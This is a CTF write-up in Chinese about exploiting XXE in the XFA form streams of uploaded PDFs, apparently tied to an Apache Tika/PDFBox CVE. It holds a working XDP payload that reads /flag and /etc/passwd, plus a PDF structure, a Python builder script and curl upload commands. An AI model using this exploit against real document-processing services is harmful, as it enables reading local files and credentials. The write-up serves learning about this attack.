---
title: PDF 上传 + XFA 动态表单：在 /AcroForm 的 /XFA 流里做 XXE 读 /flag
category: web
source_run: run-0059
date: 2026-12-14
tags: [XXE, XFA, PDF, AcroForm, Apache Tika, CVE-2025-66516, 文件读取]
---

## 题目特征

一个 PDF 上传与文本提取服务：页面只有一个 `<input type="file" accept=".pdf">`，前端
`FormData.append('file', ...)` POST `/upload`，成功后读响应里的 `data.file_id`，跳到
`/preview/<file_id>` 显示 “Extracted Text Content”。功能列表里明确写着：

```
• 标准PDF文本提取
• PDF表单与交互元素
• 基于XFA的动态表单
• 元数据提取
```

「基于 XFA 的动态表单」就是入口：XFA（XML Forms Architecture）本身是 XML，如果后端
用 Apache PDFBox/Tika 解析它且没禁用 DTD/外部实体，就能在 XFA 里读本地文件
（公开分析归因 **CVE-2025-66516**）。

本题的实例在题面里就标注了「该题目镜像已丢失」：直接 TCP 80/443/5000 全部超时，
`HTTP=000`。所以下面的链来自多份公开 writeup 的交叉验证，**本 run 没有在线复核**；
不能把 WP 里的 flag 当成自己实例的答案。

## 关键步骤

### 1. 构造 XDP 载荷

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///flag">
]>
<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/">
  <field><value><text>&xxe;</text></value></field>
</xdp:xdp>
```

- `<!DOCTYPE data [...]>` 定义内部 DTD；非验证解析器不会拿 `data` 和根元素名做严格匹配。
- `<!ENTITY xxe SYSTEM "file:///flag">` 是外部实体；先换成 `file:///etc/passwd` 验证。
- 实体引用要放在**实际会被提取的文本节点**里（`<text>` 或 `xfa:data`），否则解析了也
  不回显。

### 2. 封进 PDF 的 /XFA 流

最小结构（参考 WP，依赖 PDFBox 的恢复模式）：

```text
%PDF-1.4
1 0 obj << /Type /Catalog /AcroForm 2 0 R >> endobj
2 0 obj << /XFA 3 0 R >> endobj
3 0 obj << /Length N >> stream
...XDP XML...
endstream endobj
trailer << /Root 1 0 R >>
%%EOF
```

关键是 `Catalog → /AcroForm → /XFA` 这条引用链。更稳妥的写法是补全 `/Pages`、一个空白页、
`/Fields []` 和 xref：

```text
1 0 obj  << /Type /Catalog /Pages 2 0 R /AcroForm 5 0 R >>
2 0 obj  << /Type /Pages /Kids [4 0 R] /Count 1 >>
3 0 obj  << /Length N >> stream ... endstream
4 0 obj  << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>
5 0 obj  << /Fields [] /XFA 3 0 R >>
```

也有用 `%PDF-1.7` + 直接拼 XDP 的「伪 PDF」成功的写法，说明后端解析 PDF 失败/降级时
仍可能把 XFA XML 送进 XML 解析器；稳妥起见先用完整结构。

### 3. 上传并读预览

```bash
curl -s -F "file=@xxe.pdf;type=application/pdf" http://<HOST>/upload
# {"data":{"file_id":"..."}}
curl -s "http://<HOST>/preview/<file_id>" | grep -A3 'Extracted Text'
```

预览页的 “Extracted Text Content” 里出现 `/flag` 的内容即成功。`UniCTF{` + 36 字符
UUID + `}` 正好 44 字节，可以和页面的 “Extracted Size: 44 bytes” 对一下。

## 可复用命令

```python
#!/usr/bin/env python3
"""Minimal PDF/XFA XXE builder. 用法: python3 make_xxe.py /flag out.pdf"""
import sys

def build_pdf(xml: str) -> bytes:
    data = xml.encode()
    return (
        b"%PDF-1.4\n"
        b"1 0 obj\n<< /Type /Catalog /AcroForm 2 0 R >>\nendobj\n\n"
        b"2 0 obj\n<< /XFA 3 0 R >>\nendobj\n\n"
        b"3 0 obj\n<< /Length " + str(len(data)).encode() + b" >>\nstream\n"
        + data + b"\nendstream\nendobj\n\n"
        b"trailer\n<< /Root 1 0 R >>\n%%EOF\n"
    )

path = sys.argv[1]
xml = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file://{path}">
]>
<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/">
  <field><value><text>&xxe;</text></value></field>
</xdp:xdp>
'''
open(sys.argv[2], "wb").write(build_pdf(xml))
```

```bash
python3 make_xxe.py /etc/passwd passwd.pdf
curl -s -F "file=@passwd.pdf;type=application/pdf" http://<HOST>/upload
# 成功读到 /etc/passwd 后，把 path 换成 /flag 再来一次
```

## 踩坑 / 失败路径

- **实例已丢失**：题面写「镜像已丢失」时，直连超时不是 payload 错；先看网关状态
  （`r507`），再决定是否只能走公开 WP。
- **只把 XML 塞进 PDF**：没有 `Catalog → /AcroForm → /XFA` 的引用链，解析器不会走
  XFA 路径。
- **实体没被提取**：把 `&xxe;` 放进 `<text>` 或 `xfa:data` 的实际值里；只放在注释/
  属性里可能不会被文本提取器带出。
- **预览不回显**：先用 `/etc/passwd` 判断是「读不到」还是「不回显」；再换完整 XFA
  结构（template + xfa:datasets）。
- **多题 WP 取错 flag**：一篇 UNICTF Web 全解里每节一个 flag，第一个可能是
  `UniCTF{${uuid}}` 模板串；按标题/锚点归属（`r506`）。
- **实例 flag 不同**：同题不同场次的 UUID 不同；WP 的 flag 不是通用答案，平台可能拒。
- **`flag_format` 不符**：平台声明 `flag{...}`，实际 `UniCTF{...}`；按回显判。
- **把 followup 的 writeup 当证据**：run 自己生成的报告是
  `evidence_eligible=false`，只能当资料。

相关方法：[[Web-从信号到入口]]（入口路由与文件读取）、[[writeup-检索与复用]]（多题 WP 的
flag 归属与来源判定）。
